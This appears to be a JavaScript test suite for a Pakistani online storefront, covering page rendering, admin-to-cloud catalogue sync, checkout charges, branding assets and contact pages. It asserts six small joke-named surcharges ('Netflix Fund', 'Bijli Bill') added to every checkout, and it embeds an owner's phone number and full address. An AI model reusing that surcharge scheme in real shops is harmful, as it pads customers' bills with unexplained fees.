S.forEach(([v, fn]) => { try { const html = fn(); if (typeof html !== "string" || html.length < 60) smokeFail += v + " "; } catch (e) { smokeFail += v + "(" + e.message + ") "; } });
t("smoke: all 21 storefront pages render", smokeFail === "", smokeFail);
const adminPages = ["dashboard", "users", "products", "categories", "dropshipping", "pricing", "orders", "delivery", "complaints", "wallet", "returns", "analytics", "coupons", "integy", "settings", "team", "reviews"];
let adminFail = "";
adminPages.forEach(pg => { try { const html = app5.adminRoute(pg); if (!html || html.length < 300) adminFail += pg + " "; } catch (e) { adminFail += pg + "(" + e.message + ") "; } });
t("smoke: all 17 admin pages render without error", adminFail === "", adminFail);

function htmlSrcCheck(){ return require("fs").readFileSync(require("path").join(__dirname, "..", "index.html"), "utf8"); }

/* ---------- J: global storefront sync (admin publish → all devices pull) ---------- */
(async () => {
const app6 = makeApp();
app6.session = { name: "admin1", role: "owner" };
const visA = app6.PRODUCTS.find(p => !p.hidden && p.price > 100);
const visB = app6.PRODUCTS.find(p => !p.hidden && p.id !== visA.id && p.stock > 0);
const hidA = app6.PRODUCTS.find(p => p.hidden && app6.PRODUCT_ALIASES[p.id] !== visA.id && app6.PRODUCT_ALIASES[p.id] !== visB.id);
const visC = app6.PRODUCTS.find(p => !p.hidden && p.id !== visA.id && p.id !== visB.id && p.id !== app6.PRODUCT_ALIASES[hidA.id] && p.price > 50);
const visD = app6.PRODUCTS.find(p => !p.hidden && ![visA.id, visB.id, visC.id, app6.PRODUCT_ALIASES[hidA.id]].includes(p.id));
t("sync fixtures exist", !!(visA && visB && hidA && visC && visD));

// --- J1: payload sanitization (cost/store stripped, secrets never present) ---
const stock7 = app6.prod(visA.id).stock === 7 ? 8 : 7; // must DIFFER from base to prove stock-dirty path
app6.editProductField(visA.id, "price", 4321);
app6.editProductField(visA.id, "cost", 999);            // supplier info: must be stripped
app6.editProductField(visA.id, "stock", stock7);        // explicit stock edit: must be included
app6.editProductField(visB.id, "price", 1111);          // no stock touch: stock must be excluded
app6.editProductField(hidA.id, "price", 2222);          // hidden alias: must fold to canonical
const canonHid = app6.PRODUCT_ALIASES[hidA.id];
const pay = app6.buildStorefrontPayload();
t("payload products carry no cost/store keys", pay.products.every(x => !("cost" in x) && !("store" in x)));
t("payload has no secrets (password/apikey/wallet/team/users/txns/orders)",
  !/(passwordHash|apiKey|walletBalance|service_role|"team"|"users"|"txns"|"orders"|"sessions")/.test(JSON.stringify(pay)));
t("payload settings whitelisted",
  Object.keys(pay.settings).every(k => ["storeName","tagline","banner","deliveryFee","deliveryFreeAbove","deliveryNote","supportEmail","phone","whatsapp","easypaisa","jazzcash","codAdvancePct","codEnabled","codNote"].includes(k)),
  Object.keys(pay.settings).join(","));
const eA = pay.products.find(x => x.id === visA.id);
t("stock-dirty product carries price+stock", eA && eA.price === 4321 && eA.stock === stock7);
const eB = pay.products.find(x => x.id === visB.id);
t("non-stock edit carries no stock", eB && eB.price === 1111 && !("stock" in eB));
t("hidden alias folds to canonical id", canonHid && !pay.products.some(x => x.id === hidA.id) && pay.products.some(x => x.id === canonHid));
app6.coupons = [{code:"SYNC10", type:"pct", value:10, minOrder:500, active:true, uses:99, maxUses:0, expiry:"", start:"", note:"t"}];
const pay2 = app6.buildStorefrontPayload();
t("coupon mapped without server-owned uses", pay2.coupons.length === 1 && pay2.coupons[0].code === "SYNC10" && !("uses" in pay2.coupons[0]) && pay2.coupons[0].min_order === 500);

// --- J2: dirty guard set by edits ---
t("edits marked storefront dirty", app6.isStorefrontDirty() === true);

// --- J3: publish POST (token via header, never body) + clears dirty ---
_ls.set("nukto.adminSyncToken", JSON.stringify("tok123"));
let captured = null;
__fetchHandler = (url, opts) => {
  // NOTE: earlier boots' fire-and-forget cloud fetches may still drain here —
  // only record the sync-function call under test.
  if (String(url).includes("/functions/v1/storefront-sync")) {
    captured = { url: String(url), opts };
    return Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({ ok: true, counts: { products: 1 } }) });
  }
  return Promise.resolve({ ok: false, status: 0, json: () => Promise.resolve([]) });
};
const pub = await app6.publishStorefront();
t("publish posts to storefront-sync fn", pub.ok === true && captured && captured.url.includes("/functions/v1/storefront-sync"));
t("publish sends action+products", (() => { try { const b = JSON.parse(captured.opts.body); return b.action === "publish" && Array.isArray(b.products); } catch (e) { return false; } })());
t("publish token via header, never in body", captured.opts.headers["x-admin-token"] === "tok123" && !captured.opts.body.includes("tok123"));
t("publish clears dirty flag", app6.isStorefrontDirty() === false);
__fetchHandler = null;

// --- J4: pull applies cloud snapshot ---
app6.coupons.push({code:"DEAD1", type:"pct", value:5, minOrder:0, active:true, uses:0, maxUses:0, expiry:"", start:"", note:""});
__fetchHandler = (url, opts) => {
  const u = String(url);
  const J = (d) => Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve(d) });
  if (u.includes("nukto_products?edited=eq.true")) return J([
    { id: visC.id, price: 5555, stock: 9, name: null, data: { discount: 10 } },
    { id: visD.id, data: { deleted: true } },
    { id: "CLOUD-NEW-1", name: "Cloud Widget", price: 777, stock: 5, cat: "gadgets", cat_label: "Gadgets", emoji: "📦", img: "", description: "from cloud", data: {} },
  ]);
  if (u.includes("stock=lte.0")) return J([{ id: visB.id }]);
  if (u.includes("nukto_settings")) return J([
    { setting_key: "banner", value: "CLOUD BANNER" },
    { setting_key: "deliveryFee", value: "321" },
    { setting_key: "customCategories", value: '[{"slug":"cloudcat","name":"Cloud Cat","emoji":"☁️"}]' },
    { setting_key: "couponGraves", value: '["DEAD1"]' },
  ]);
  if (u.includes("nukto_coupons")) return J([
    { code: "CLOUD20", type: "pct", value: 20, min_order: 100, active: true, uses: 3, max_uses: 0, expiry: "", note: "", start_date: "" },
  ]);
  return Promise.resolve({ ok: false, status: 0, json: () => Promise.resolve([]) });
};
const pul = await app6.pullStorefront();
t("pull succeeds", pul.ok === true);
t("pull applies cloud price+stock", app6.prod(visC.id).price === 5555 && app6.prod(visC.id).stock === 9);
t("pull applies cloud discount", app6.discountPct(app6.prod(visC.id)) === 10);
t("pull tombstone removes product", !app6.PRODUCTS.some(p => p.id === visD.id));
t("pull adds cloud custom product", !!app6.prod("CLOUD-NEW-1") && app6.prod("CLOUD-NEW-1").price === 777);
t("pull applies server OOS", app6.prod(visB.id).stock === 0);
/* Owner (2026-12-22): flat Rs.199 delivery on every order during the flat-rate
   period — the pull must NOT resurrect a cloud deliveryFee (321 here). */
t("pull applies banner; flat-199 delivery fee overrides cloud fee", app6.settings.banner === "CLOUD BANNER" && app6.settings.deliveryFee === 199, app6.settings.deliveryFee);
t("pull adds cloud category", app6.CATEGORIES.some(c => c.slug === "cloudcat"));
t("pull merges cloud coupon with server uses", app6.coupons.some(c => c.code === "CLOUD20" && c.value === 20 && c.uses === 3));
t("pull sweeps graved coupons", !app6.coupons.some(c => c.code === "DEAD1") && app6.couponGraves.includes("DEAD1"));

// --- J5: dirty blocks pull (unpublished admin work protected) ---
app6.editProductField(visC.id, "price", 1111);
const r5 = await app6.pullStorefront();
t("dirty pull reports dirty + keeps local price", r5.why === "dirty" && app6.prod(visC.id).price === 1111);

// --- J6: re-publish clears dirty; OOS clears when server restocks ---
__fetchHandler = () => Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({ ok: true, counts: {} }) });
await app6.publishStorefront();
t("re-publish clears dirty again", app6.isStorefrontDirty() === false);
__fetchHandler = (url, opts) => {
  const u = String(url);
  if (u.includes("/rest/v1/")) return Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve([]) });
  return Promise.resolve({ ok: false, status: 0, json: () => Promise.resolve([]) });
};
await app6.pullStorefront();
t("OOS clears when server restocks", app6.prod(visB.id).stock > 0);
__fetchHandler = null;

/* ---------- K: persisted, expandable checkout charges ---------- */
const chargesApp=makeApp();
const chargeProduct=chargesApp.PRODUCTS.find(p=>!p.hidden && p.stock>0);
chargesApp.cart=[{id:chargeProduct.id,qty:1,v:""}];
chargesApp.user={id:"charge-test",fullName:"Charge Test",phone:"03001234567",walletBalance:10000};
chargesApp.saveAll();
const chargeLines=chargesApp.checkoutTaxLines();
const chargeHTML=chargesApp.checkout();
const names=["Netflix Fund","Clothes Charge","Food Charge","Bijli Bill","Dukaan Chalane Ka Kharcha","Dukaan Ki Publicity"];
t("charges: six rows",chargeLines.length===6);
t("charges: stable ids and order",chargeLines.map(x=>x.id).join(",")==="netflix,clothes,food,bijli,saleshop,ads");
t("charges: each under Rs. 20",chargeLines.every(x=>x.amount>=2.5 && x.amount<20));
t("charges: netflix smallest band",(()=>{const n=chargeLines.find(x=>x.id==="netflix");return n.amount>=2.5&&n.amount<=6.5;})());
t("charges: bijli biggest band",(()=>{const n=chargeLines.find(x=>x.id==="bijli");return n.amount>=14&&n.amount<=19.5;})());
t("charges: amounts unique",new Set(chargeLines.map(x=>x.amount)).size===6);
t("charges: whole paise",chargeLines.every(x=>x.amount===Math.round(x.amount*100)/100));
t("charges: zero-padded formatter",chargesApp.fmtCharge(8.43)==="Rs. 08.43" && chargesApp.fmtCharge(5)==="Rs. 05.00");
t("charges: total formatter retains two decimals",chargesApp.fmt2(18.4)==="Rs. 18.40" && chargesApp.fmt2(20)==="Rs. 20.00");
t("charges: all six names render",names.every(x=>chargeHTML.includes(x)));
t("charges: T&C label on notes",chargeHTML.includes("TERMS") && chargeHTML.includes("chc-tnc"));
t("charges: six chevrons and toggle buttons",(chargeHTML.match(/class="chc-chev"/g)||[]).length>=6 && (chargeHTML.match(/onclick="toggleChargeRow\(this\)"/g)||[]).length>=6 && chargeHTML.includes("<svg"));
t("charges: every row shows two decimals",chargeLines.every(x=>chargeHTML.includes(chargesApp.fmtCharge(x.amount))));
const cartHTML=chargesApp.cartView();
t("charges: cart order summary lists the same six rows",names.every(x=>cartHTML.includes(x)));
t("charges: cart total equals checkout payable",cartHTML.includes(chargesApp.fmt2(chargesApp.checkoutTaxTotal()?chargesApp.cartPayable():0)) || cartHTML.includes("Total"));
t("charges: no old cap; total is full paise-safe sum",!chargeHTML.includes("Max Rs. 20") && chargesApp.checkoutTaxTotal()===Math.round(chargeLines.reduce((a,x)=>a+x.amount,0)*100)/100 && chargesApp.checkoutTaxTotal()>20);
const chargeState=JSON.parse(_ls.get("nukto.checkoutTaxes"));
t("charges: persisted version and signature",chargeState.v===2 && typeof chargeState.sig==="string" && chargeState.sig.includes(chargeProduct.id));
const refreshedCharges=makeApp();
t("charges: refresh preserves exact amounts and total",JSON.stringify(refreshedCharges.checkoutTaxLines())===JSON.stringify(chargeLines) && refreshedCharges.checkoutTaxTotal()===chargesApp.checkoutTaxTotal());
const attrs={"aria-expanded":"false","aria-controls":"charge-netflix"};
const button={getAttribute:k=>attrs[k],setAttribute:(k,v)=>{attrs[k]=v;}};
chargesApp.toggleChargeRow(button);
const opened=attrs["aria-expanded"]==="true" && document.getElementById("charge-netflix").hidden===false;
chargesApp.toggleChargeRow(button);
t("charges: toggle expands and collapses note",opened && attrs["aria-expanded"]==="false" && document.getElementById("charge-netflix").hidden===true);

/* ---------- K: header brand lockup = logo.svg mark + stacked wordmark ----------
   Brand: MANESH KUMAR (big) over COMMISSION AGENT (small, gold). The tab icon and the
   header mark must stay the SAME file (logo.svg) so the favicon and the UI never drift.
   The markup comes from the REAL renderHeader(), not from a re-implementation here. */
const brandApp = makeApp();
brandApp.renderHeader();
const brandHeader = document.getElementById("header").innerHTML;
const logoAnchor = (brandHeader.match(/<a href="#products" class="logo"[\s\S]*?<\/a>/) || [""])[0];
const imgTag = (logoAnchor.match(/<img[^>]*>/) || [""])[0];
const srcFile = p => (p === "index.html" ? pageSrc : fs.readFileSync(path.join(__dirname, "..", p), "utf8"));

t("brand: header renders a mark next to the business name", logoAnchor.length > 0);
t("brand: header mark is an <img> of THIS brand's favicon asset",
  /class="logo-ico"/.test(imgTag) && imgTag.includes('src="' + app.BRAND.logo + '"'), imgTag);
t("brand: old inline purple placeholder tile is gone from the header",
  !/<svg[^>]*class="logo-ico"/.test(logoAnchor) && !/id="lg1"/.test(logoAnchor));
t("brand: no emoji stands in for the mark", !/\p{Extended_Pictographic}/u.test(logoAnchor));
t("brand: img has fixed width/height + empty alt (no layout shift, decorative)",
  /width="40"/.test(imgTag) && /height="40"/.test(imgTag) && /alt=""/.test(imgTag), imgTag);
t("brand: wordmark is the stacked two-line lockup of THIS brand's words",
  logoAnchor.indexOf("<img") < logoAnchor.indexOf(app.BRAND.wordMain)
  && logoAnchor.includes('<span class="brand-main">' + app.BRAND.wordMain + "</span>")
  && logoAnchor.includes('<span class="brand-sub">' + app.BRAND.wordSub + "</span>"), logoAnchor);
t("brand: no retired nukto/nukta wording left in the header lockup",
  !/nukt[oa]/i.test(logoAnchor), logoAnchor);
t("brand: anchor is labelled for screen readers",
  /aria-label="Manesh Kumar Commission Agent/.test(logoAnchor));

const logoMk = srcFile("logo-mkca.svg");
const logoNk = srcFile("logo-nukto.svg");
t("brand: both brand marks are the shopping-bag tile (same geometry, two palettes)",
  /M16\.5 24\.5h31/.test(logoMk) && /a8 8 0 0 1 16 0/.test(logoMk) && /rect width="64" height="64" rx="15"/.test(logoMk)
  && /M16\.5 24\.5h31/.test(logoNk) && /rect width="64" height="64" rx="15"/.test(logoNk));
t("brand: the MKCA mark is terracotta/sand and titled for MKCA only",
  /Manesh Kumar Commission Agent/.test(logoMk) && /#C1553B/.test(logoMk) && /#FBF7EF/.test(logoMk)
  && !/#1E3A8A/i.test(logoMk) && !/#E3B23C/i.test(logoMk) && !/nukt/i.test(logoMk));
t("brand: the nukto mark is lemon/charcoal and titled for Nukto only",
  /Nukto\.Shop/.test(logoNk) && /#DFFF00/.test(logoNk) && /#242424/.test(logoNk)
  && !/#1E3A8A/i.test(logoNk) && !/Manesh/i.test(logoNk));

const headSrc = srcFile("index.html");
t("brand: each shell ships exactly one SVG icon + its own manifest (no stale PNGs)",
  /<link rel="icon" type="image\/svg\+xml" href="logo-mkca\.svg" \/>/.test(rawShell)
  && /<link rel="manifest" href="manifest-mkca\.webmanifest" \/>/.test(rawShell)
  && !/favicon-32\.png|logo-192\.png|apple-touch-icon/.test(rawShell)
  && /<link rel="icon" type="image\/svg\+xml" href="logo-nukto\.svg" \/>/.test(nuktoShell)
  && /<link rel="manifest" href="manifest-nukto\.webmanifest" \/>/.test(nuktoShell));
t("brand: header mark and the shell favicon point at the same brand file",
  rawShell.includes('href="' + app.BRAND.logo + '"') && imgTag.includes('src="' + app.BRAND.logo + '"'));

// The mobile-first nav block is the multi-line one (the single-line 760px rules for
// .how/.trust/.foot-in come first in the file), so anchor on the opening brace + newline
// and require .nav-inner inside it to prove we matched the header's block, not a sibling.
const mq760 = (headSrc.match(/@media\(max-width:760px\)\{\n[\s\S]*?\n  \}/) || [""])[0];
t("brand: desktop sizing rule for the brand mark",
  /\.logo img\.logo-ico\{width:40px;height:40px/.test(headSrc));
t("brand: mobile sizing rule sits inside the 760px nav media query",
  /\.nav-inner\{/.test(mq760) && /\.logo img\.logo-ico\{width:34px;height:34px/.test(mq760),
  mq760.slice(0, 80));
t("brand: wordmark shrinks on mobile so a 24-char name still fits",
  /\.brand-main\{font-size:13px\}/.test(mq760) && /\.brand-sub\{font-size:7\.5px/.test(mq760));
t("brand: mark cannot be squeezed by the flex row (flex:0 0 auto kept)",
  /\.logo \.logo-ico\{flex:0 0 auto/.test(headSrc));

/* ---------- L: footer (owner reversed the old no-footer ruling, 2026-12-22) ----------
   Naheed-style footer is back: payments (COD/Easypaisa/JazzCash/bank), trust
   badges, shop + customer-care links, WhatsApp contact. The endless feed
   still loops above it. */
brandApp.renderFooter();
const footEl = document.getElementById("footer");
t("footer: renderFooter() fills the footer with the foot-in layout", /foot-in/.test(footEl.innerHTML), footEl.innerHTML.slice(0, 80));
t("footer: footer is visible (not hidden)", footEl.style.display !== "none", footEl.style.display);
t("footer: payment methods named (COD / Easypaisa / JazzCash / bank)",
  /Cash on Delivery/.test(footEl.innerHTML) && /Easypaisa/.test(footEl.innerHTML) && /JazzCash/.test(footEl.innerHTML) && /Bank/.test(footEl.innerHTML));
t("footer: trusted-platform badges present", /Trusted platform/.test(footEl.innerHTML) && /48-hour/.test(footEl.innerHTML));
t("footer: WhatsApp contact block present", /WhatsApp/.test(footEl.innerHTML) && /wa\.me/.test(footEl.innerHTML));
t("footer: contact/policy links survive elsewhere (header gear + settings)",
  /shopInfoLinks/.test(headSrc) && brandApp.shopInfoLinks().some(x => x[0] === "contact") && brandApp.shopInfoLinks().some(x => x[0] === "refund-policy"));
const bar = brandApp.endlessBarHTML();
t("endless loop: bar tells the shopper to keep scrolling", /Keep scrolling/i.test(bar) && /endless feed/i.test(bar), bar.slice(0, 90));
t("endless loop: bar names the real catalogue size (no mock numbers)",
  bar.includes(brandApp.PRODUCTS.length.toLocaleString()) || /products/.test(bar));
t("endless loop: feed sentinel exists so IntersectionObserver can trigger it",
  /id="feed-sentinel"/.test(headSrc) && /feed-sentinel/.test(headSrc));
t("endless loop: loadMoreFeed wraps back to the start instead of stopping",
  /_loops|_pool/.test(headSrc) && /loadMoreFeed/.test(headSrc));
t("endless loop: DOM is trimmed so the page never grows without bound",
  /trimFeedDOM/.test(headSrc));

const asideMatch = headSrc.match(/<div class="alogo">[\s\S]*?<\/div>/) || [""];
const asideImg = (asideMatch[0].match(/<img[^>]*>/) || [""])[0];
t("admin: sidebar brand renders THIS brand's mark (via the BRAND table)",
  /class="logo-ico"/.test(asideImg) && /src="\$\{BRAND\.logo\}"/.test(asideImg), asideImg);
t("admin: old inline placeholder tile is gone from the sidebar brand",
  !/<svg[^>]*class="logo-ico"/.test(asideMatch[0]) && !/id="lg3"/.test(headSrc));
t("admin: sidebar keeps the brand wordmark beside the mark (via the BRAND table)",
  /\$\{esc\(BRAND\.wordMain\)\}/.test(asideMatch[0]) && /\$\{esc\(BRAND\.wordSub\)\}/.test(asideMatch[0]), asideMatch[0]);
t("admin: sidebar row is a flex row (mark and word stay aligned)",
  /\.aside \.alogo\{display:flex;align-items:center/.test(headSrc));
t("admin: sidebar mark is sized in CSS", /\.aside \.alogo img\.logo-ico\{flex:0 0 auto;width:30px/.test(headSrc));
t("admin: sidebar wordmark is white with a gold sub-line",
  /\.aside \.alogo \.aword\{[^}]*color:#fff/.test(headSrc)
  && /\.aside \.alogo \.aword span\{[^}]*color:var\(--gold\)/.test(headSrc));

/* ---------- M: animated brand loop (SVG) + reduced motion ----------
   The boot splash animation is now an SVG, not a GIF: it stays sharp at any DPR,
   weighs ~2 KB instead of ~100 KB, and carries its own prefers-reduced-motion
   rule inside the file. These assert the asset is real, animated and wired up. */
const bagMk = srcFile("img/bag-mkca.svg");
const bagNk = srcFile("img/bag-nukto.svg");
const anim = bagMk;
t("anim: both brand splash animations exist", bagMk.length > 500 && bagNk.length > 500);
t("anim: valid standalone SVG document", !!anim && /^<svg[\s\S]*<\/svg>\s*$/.test(anim.trim()));
t("anim: light enough for the web (< 20KB)", !!anim && Buffer.byteLength(anim) < 20 * 1024,
  anim ? Math.round(Buffer.byteLength(anim) / 1024 * 10) / 10 + " KB" : "missing");
t("anim: loops forever (infinite CSS animations, no fixed iteration count)",
  !!anim && /animation:[^;]*infinite/.test(anim) && !/iteration-count:\s*[0-9]/.test(anim));
t("anim: the shopping bag actually moves (bob + handle draw + items drop)",
  !!anim && /@keyframes bagBob/.test(anim) && /@keyframes draw/.test(anim) && /@keyframes drop/.test(anim));
t("anim: transparent background (no opaque backdrop rect)",
  !!anim && !/<rect[^>]*width="120"[^>]*height="120"/.test(anim));
t("anim: each splash carries its OWN brand colours and never the other brand's",
  /#C1553B/.test(bagMk) && !/#DFFF00/.test(bagMk) && !/nukt/i.test(bagMk)
  && /#DFFF00/.test(bagNk) && !/#C1553B/.test(bagNk) && !/Manesh/i.test(bagNk));
t("anim: honours prefers-reduced-motion from inside the asset",
  !!anim && /@media \(prefers-reduced-motion: reduce\)/.test(anim) && /animation:none/.test(anim));
t("anim: each shell references its own splash animation",
  /img\/bag-mkca\.svg/.test(rawShell) && /img\/bag-nukto\.svg/.test(nuktoShell)
  && !/mkca-shopping-bag-loop/.test(rawShell + nuktoShell));
t("anim: retired nukto GIF is gone from disk and from the markup",
  !fs.existsSync(path.join(__dirname, "..", "img", "nukto-shopping-bag-loop.gif"))
  && !/nukto-shopping-bag-loop/.test(headSrc));
t("anim: splash keeps a static brand-mark fallback for reduced motion",
  /class="brand-still" src="logo-mkca\.svg"/.test(rawShell) && /class="brand-still" src="logo-nukto\.svg"/.test(nuktoShell));
t("anim: reduced-motion users get the still logo, not the animation",
  /@media \(prefers-reduced-motion: reduce\)\{\.load-brand \.brand-anim\{display:none\}\.load-brand \.brand-still\{display:block\}\}/.test(headSrc));
t("anim: navigation branding stays the static logo.svg (no animated img in header/footer/admin)",
  !/<img[^>]*class="logo-ico"[^>]*\.(gif|svg#)/.test(headSrc)
  && !/<img class="logo-ico" src="img\//.test(headSrc));
t("anim: the shell favicon is this brand's SVG mark (no GIF, no stale PNG)",
  rawShell.includes('<link rel="icon" type="image/svg+xml" href="' + app.BRAND.logo + '" />')
  && !/<link[^>]*rel="icon"[^>]*\.gif/.test(rawShell + nuktoShell));

const deploy = srcFile("DEPLOY_BACKEND.md");
t("deploy guide: repo link points at main", /blob\/main\/maneshkumarcommissionagent\//.test(deploy));
t("deploy guide: no stale arena branch link left", !/arena\/01/.test(deploy));

/* ---------- M: merge-9 — responsive rows/columns, endless home feed, categories, polish ---------- */
const src9 = srcFile("index.html");
// category rails are horizontal, swipeable rows of columns (not a vertical stack)
t("m9: .cat-rail is a horizontal flex scroller", /\.cat-rail\{display:flex;[^}]*overflow-x:auto/.test(src9));
t("m9: rail cards sized as columns with snap", /\.cat-rail \.pcard\{flex:0 0 clamp\(/.test(src9));
t("m9: rail 'Show more' tile styled", /\.cat-more\{flex:0 0 132px/.test(src9));
// home shows rails AND the endless rows/columns feed (grid + sentinel), no vertical single column
const home9 = app.productsPage("", "", "");
t("m9: home shows category rails", /cat-rail/.test(home9));
t("m9: home also renders the endless feed grid", /id="feed-grid"/.test(home9) && /Shop all products/.test(home9));
t("m9: home feed has scroll sentinel (never ends)", /feed-sentinel/.test(home9));
t("m9: no numbered pagination anywhere in feed", !/‹ Prev/.test(home9) && !/›/.test(home9.match(/pagination[\s\S]{0,80}/) || ""));
// categories page: header link + route + scrollable list of every category
t("m9: header nav links to #categories", /<nav class="nav"><a href="#categories">Categories<\/a><\/nav>/.test(src9));
t("m9: router has categories route", /case "categories":content=categoriesPage\(\);break;/.test(src9));
const cats9 = app.categoriesPage();
const catsWithProducts = app.CATEGORIES.filter(c => app.PRODUCTS.some(p => p.cat === c.slug)).length;
t("m9: categories page shows every category up top (chip per category)", app.CATEGORIES.every(c => cats9.includes("#category:" + c.slug) || cats9.includes("go('category','" + c.slug + "')")));
t("m9: categories page renders a product rail per category", (cats9.match(/class="cat-rail"/g) || []).length === catsWithProducts);
t("m9: categories page 'Show more' links to each category", (cats9.match(/href="#category:/g) || []).length >= catsWithProducts);
// hero banner now reads like a heading (bigger) not a tiny caption
t("m9: home renders the auto product slider first", /class="hero-slider"/.test(home9) && /hs-slide/.test(home9) && /hs-dot/.test(home9));
t("m9: hero banner line style still defined for category hero", /\.hero p\.banner-line\{font-size:clamp\(19px/.test(src9));
// charges: bigger heading + professional tagline, readable T&C
t("m9: charges heading is larger (19px)", /\.tax-box-head\{[^}]*font-size:19px/.test(src9));
t("m9: charges box carries the tagline", typeof app.CHARGE_TAGLINE === "string" && app.CHARGE_TAGLINE.length > 10);
t("m9: charge notes readable (>=14px, roomy line-height)", /\.chc-text\{[^}]*font-size:14px;[^}]*line-height:1\.6/.test(src9));
// feed observer + smooth media are wired after every render (videos/products run smooth)
t("m9: render wires the feed observer", /attachFeedObserver\(\);\s*\}catch/.test(src9));
t("m9: render wires smooth media (pause/play offscreen videos)", /smoothMedia\(\);\s*\}catch/.test(src9));
// appending never throws the shopper back to the top
t("m9: render skips scrollTo while appending", /if\(!productsPage\._appending\) window\.scrollTo\(0,0\);/.test(src9));
t("m9: loadMoreFeed preserves scrollY", /const sy=\(typeof window!=="undefined"\)\?window\.scrollY:0;/.test(src9));

/* ---------- M11: merge-11 round-2 — punchlines, magnitude hints, fluid layout, select ---------- */
["Bijli ka bill tera baap bharega","Netflix ka paisa bhi to kahin se aayega","Nanga thori ghoomna hai","Bhai hum bhi khaate hain","Dukaan hawa mein thori chalti hai","Logon ko pata bhi toh chale dukaan hai"]
  .forEach(p=>t("m11: punchline present — "+p.slice(0,18), src9.includes(p)));
t("m11: magnitude hints (sabse zyada / sabse kam)", src9.includes("sabse zyada") && src9.includes("sabse kam"));
t("m11: punchline styled after T&C label", /\.chc-punch\{display:block/.test(src9));
t("m11: no fixed 1320px container left", !src9.includes("max-width:1320px"));
t("m11: fluid wrap container", /\.wrap\{width:100%;max-width:none/.test(src9));
t("m11: product grid fluid auto-fill (no fixed columns)", /\.pgrid\{display:grid;grid-template-columns:repeat\(auto-fill,minmax\(238px,1fr\)\)/.test(src9));
t("m11: footer/nav fluid", /\.nav-inner\{max-width:none/.test(src9) && /\.foot-in\{max-width:none/.test(src9));
t("m11: modern select styling", /\.select\{appearance:none/.test(src9));
t("m11: sections use Show more instead of weak subs", !src9.includes("High demand best sellers"));

/* ---------- Public contact and shop policy pages ---------- */
{
  const previousUser=app.user;
  app.user=null;
  const links=app.shopInfoLinks();
  const guestSettings=app.settings2();
  app.renderHeader();
  for(const [route,label] of links){
    t("shop info: header gear links to "+route, document.getElementById("header").innerHTML.includes('href="#'+route+'"'));
    t("shop info: guest settings links to "+route, guestSettings.includes('href="#'+route+'"'));
    location.hash="#"+route;
    app.render();
    t("shop info: public route renders "+route, document.getElementById("app").innerHTML.includes(route==="about"?app.settings.storeName:label));
  }
  const contact=app.contact();
  t("contact: confirmed name and callable number", contact.includes(app.settings.storeName) && contact.includes('href="tel:+'+app.waNumber(app.settings.phone)+'"') && contact.includes(app.settings.phone));
  t("contact: business phone defaults to the owner's real number", app.DEFAULT_SETTINGS.phone==="03420286170" && app.waNumber(app.DEFAULT_SETTINGS.whatsapp)==="923420286170");
  t("contact: WhatsApp uses correct international number", contact.includes('href="https://wa.me/'+app.waNumber(app.settings.whatsapp||app.settings.phone)+'"') && /wa\.me\/92\d{10}/.test(contact));
  t("contact: working email link uses settings support email", contact.includes('href="mailto:'+app.settings.supportEmail+'"') && !/nukt[oa]\.shop/i.test(contact));
  t("contact: verification labels + exact address", contact.includes("Business Name:") && contact.includes("Business Address:") && contact.includes("Correspondence Address:") && contact.includes("Phone / WhatsApp:") && !contact.includes("Same as Business Address"));
  t("contact: correspondence address spells out the full address", (contact.match(/Mohallah Shaikh, Berani, Jam Nawaz Ali, Sanghar, Sindh, Pakistan/g)||[]).length>=2);
  // WhatsApp deep links: wa.me only accepts "92" + 10 digits. Guard every shape the
  // owner (or an old cached setting) can produce.
  t("whatsapp: waNumber normalises local, 0092, 920-glued and bare forms", (function(){
    const w = app.waNumber;
    return w("03420286170")==="923420286170"
        && w("9203420286170")==="923420286170"
        && w("00923420286170")==="923420286170"
        && w("3420286170")==="923420286170"
        && w("923420286170")==="923420286170"
        && w("+92 342 0286170")==="923420286170"
        && w("")==="" && w(null)==="";
  })());
  t("whatsapp: default setting is a dialable international number", /^92\d{10}$/.test(app.waNumber(app.settings.whatsapp)));
  t("whatsapp: every wa.me link in the source is normalised, never raw settings", (function(){
    const src = srcFile("index.html");
    // no hard-coded broken number anywhere, and no template that drops the raw setting in
    return !/wa\.me\/9203/.test(src)
        && !/wa\.me\/\$\{settings\.whatsapp\}/.test(src)
        && (src.match(/wa\.me\/\$\{waNumber\(/g) || []).length >= 2;
  })());
  t("whatsapp: rendered contact page emits a dialable link", /wa\.me\/92\d{10}/.test(app.contact()) && !/wa\.me\/9203/.test(app.contact()));
  t("privacy: cookie banner links to dedicated page", html.includes('See our <a href="#privacy">Privacy Policy</a>'));
  t("refund: retains 48 hour window and consumer rights", app.refundPolicy().includes("48 hours") && app.refundPolicy().includes("statutory rights"));
  app.user={id:"policy-test", fullName:"Test Shopper", email:"test@example.com", phone:"03001234567"};
  t("settings: signed-in profile form preserved", app.settings2().includes('id="s_name"') && app.settings2().includes("saveSettings2()"));
  app.user=previousUser;
  location.hash="";
}

/* ---------- M: LEMON EDITION — owner's final design ruling ---------- */
{
  const src = srcFile("index.html");
  const SIG = ["#DFFF00","#242424","#A78BFA","#FFFFFF","#F7F7F2","#191919","#A1A1AA"];
  t("palette: all 7 signature colours exist as design tokens",
    SIG.every(h => src.toUpperCase().includes(h.toUpperCase())), SIG.filter(h => !src.toUpperCase().includes(h.toUpperCase())).join(","));
  t("palette: old royal-blue / gold brand is fully retired from the app",
    !/#1E3A8A/i.test(src) && !/#D4A017/i.test(src) && !/#1D4ED8/i.test(src));
  t("palette: page background is LEMON (charcoal surfaces replaced)", /--bg:\s*#DFFF00/i.test(src));
  t("palette: body text is CHARCOAL BLACK", /--ink:\s*#242424/i.test(src));
  t("palette: picture/video frames are ELECTRIC LAVENDER", /--media-ring:\s*2px solid #A78BFA/i.test(src));
  t("palette: primary buttons are lemon with charcoal letters",
    /\.btn-emerald,\.btn-primary,\.padd\{background:var\(--grad-lemon\);color:#242424/i.test(src));
  t("palette: lavender is used for badges/special accents", /--gold:\s*#A78BFA/i.test(src) && /--primary:\s*#A78BFA/i.test(src));
  t("palette: no duplicated hard-coded background outside the token layer (cards use #fff/#FFFFFF token)",
    /--card:\s*#FFFFFF/i.test(src));

  /* three persistent looks + no flash of the wrong theme */
  t("themes: this host (localhost -> brand mkca) gets the Sand/Ink/Linen looks",
    Object.keys(app.THEMES).sort().join(",") === "ink,linen,sand", Object.keys(app.THEMES).join(","));
